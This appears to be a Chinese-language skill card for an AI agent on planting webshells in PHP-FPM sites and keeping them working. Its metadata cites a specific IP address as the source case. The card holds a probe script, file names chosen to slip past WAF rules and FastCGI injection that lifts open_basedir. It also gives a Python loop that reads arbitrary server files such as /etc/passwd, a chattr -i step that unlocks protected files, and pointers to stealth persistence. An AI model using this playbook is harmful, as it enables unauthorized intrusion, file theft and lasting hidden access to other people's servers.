---
name: php-fpm-shell-deployment
aliases: ["马传上去一会就没了", "FPM站马怎么落地", "webshell间歇性502", "马被清了怎么重新放", "传的马老是不稳定"]
description: Use when 在 PHP-FPM 站点落地马或马间歇性失效。
version: 1.0.0
author: 测绘引擎
metadata:
  source_ref: "107.149.107.125 宝塔 PHP5.6 案卷 2026-11-10"
---

# PHP-FPM 马落地与存活诊断（php-fpm-shell-deployment）

触发词：写马、落马、php 马、一句话、fastcgi_param、PHP_ADMIN_VALUE、auto_prepend_file、open_basedir、worker 污染、间歇性失效、时好时坏、宝塔马不给用、PHP 5.6 马。

## 一句话

> **马时好时坏 90% 不是缓存，是 worker 池里脏净混杂。** 同目录铺 3-5 个不同文件名，逐个打印 `ini_get()`，挑干净的当主马。

## 第一步：铺文件名对照，不自凭信任

同一份探针代码落 4 个不同名字，逐个访问：

```php
<?php
header('Content-Type: text/plain');
echo 'ob=' . ini_get('open_basedir') . "\n";
echo 'apf=' . ini_get('auto_prepend_file') . "\n";
echo 'uid=' . (function_exists('posix_getuid') ? posix_getuid() : 'n/a') . "\n";
echo 'php=' . PHP_VERSION . "\n";
echo 'sf=' . (function_exists('stream_socket_client') ? 'y' : 'n') . "\n";
```

目标：`ob=/`、`apf=` 空。命中即主马。

命名取舍：
- 安全名：`t.php` `tmp.php` `cache.php` `test.php` `info.php`
- 高危名：`auto.php` `fpm.php` `cmd.php` `shell.php` `upload.php`（常被 nginx 单独 `fastcgi_param` 或 WAF 规则命中）

## 为什么同一个目录里两个文件行为不一样

nginx 可以对**特定 URI/正则**单独下发 `fastcgi_param`：

```nginx
location = /data/auto.php {
    fastcgi_param PHP_VALUE "auto_prepend_file=data://text/plain;base64,...";
}
```

于是 `auto.php` 永远带毒，同目录的 `t.php` 走通用 location 就干净。
推论：**双刃** —— 看哪些路径被特殊配置过，就是看哪些路径行为与邻居不同。

## 大坑：worker 永久毒化

```
一次 PHP_ADMIN_VALUE auto_prepend_file=<坏代码> 注入
  -> 目标脚本 fatal error（语法错 / 白屏 / 超时）
  -> FPM 还原 ini 的步骤被跳过
  -> 该 worker 带着 auto_prepend_file 继续接活，直到 pm.max_requests 退休
  -> 池子烧完 => 全站 502 或全返回毒化输出

每次失败的注入 = 永久损失一个 worker。**越“修”越坏**。
```

处置优先级：
1. 一开始就**只注入 `open_basedir=/`**，不碰 `auto_prepend_file`
2. 已经毒了 → 换文件名重新落地（见上）+ 客户端重试撞干净 worker
3. 不要用“再注入一次修复”的思路，只会多烧一个

## PHP 5.6 / 7.0 语法硬约束

写马前先看 `phpversion()`。低于 7.0 时：

```php
$x = $_GET['p'] ?? '/etc/passwd';      // ❌ PHP 5.6 编译期 parse error
$x = isset($_GET['p']) ? $_GET['p'] : '/etc/passwd';   // ✅

$a ??= [];        // ❌
if (!isset($a)) $a = [];   // ✅
```

编译期 fatal 是最坏的情况：`error_reporting(0)` 挡不住，而且直接触发上面的 worker 毒化。
上线前全文搜 `??` / `??=` / `fn(` / 返回类型声明。

## 大文件分块读（撞干净 worker）

```python
PATH, CHUNK, RETRY = '/www/xxx/apps.json', 65536, 40
out, off, total = b'', 0, None
while total is None or off < total:
    for _ in range(RETRY):
        r = s.get(f'{BASE}/data/t.php', params={'p': PATH, 'o': off, 'l': CHUNK}, timeout=20)
        b = r.content
        if b.startswith(b'ERR') or b'open_basedir' in b[:200]:
            continue                      # 脏 worker，重试
        if total is None:
            total = int(b[:20]); b = b[20:]   # 首包给长度前缀
        if not b:
            continue
        out += b; off += len(b); break
    else:
        raise SystemExit(f'stuck at {off}')
```

关键：脏 worker 的响应可能是 **200 + 毒化内容**，不是错误码 → 必须按 body 特征过滤，不能只看状态码。

## `.user.ini` 的硬边界

| 现象 | 说明 |
|---|---|
| 写入 200 但不生效 | `.user.ini` 有 `user_ini.cache_ttl`（默认 300s）缓存，等轮换 |
| 某些请求生效某些不生效 | 只有部分 worker 重读了 ini → 又是池里脏净混杂 |
| 写入失败 / 改了又被改回 | 可能 `chattr +i`；`lsattr` 确认后用 `chattr -i`（需 root） |
| 上级目录的 `.user.ini` 优先级更高 | 宝塔常见：站点根 + `data/` 两层同时存在，只改一层不够 |

## 快速分诊

```
马能用吗？
  ├─ 完全不能用  -> 看 HTTP 码；404=路径错；500=语法错；403=WAF
  ├─ 时好时坏    -> 铺文件名对 ini（本文第一节）
  ├─ 返回别人的内容 / 乱码 -> worker 被 auto_prepend 毒化
  └─ open_basedir 报错 -> 走 fpm-openbasedir-bypass 的 FastCGI 注入，只进 open_basedir
```

## 与其他 Skill 的关系

| 场景 | 去哪 |
|---|---|
| 需要绕过 open_basedir 读全盘 | `fpm-openbasedir-bypass`（FastCGI 注入 open_basedir=/） |
| disable_functions 禁了命令执行 | `php-disable-functions-ops` |
| 需要长期隐藏马 | `webshell-stealth-persistence` |
| 本卡 | 马“能不能用、稳不稳、为什么时好时坏” |

## 参考

- `references/fpm-worker-poisoning.md` —— 宝塔 PHP 5.6 实测：四文件名 ini 对照、毒化根因、分块读骨架
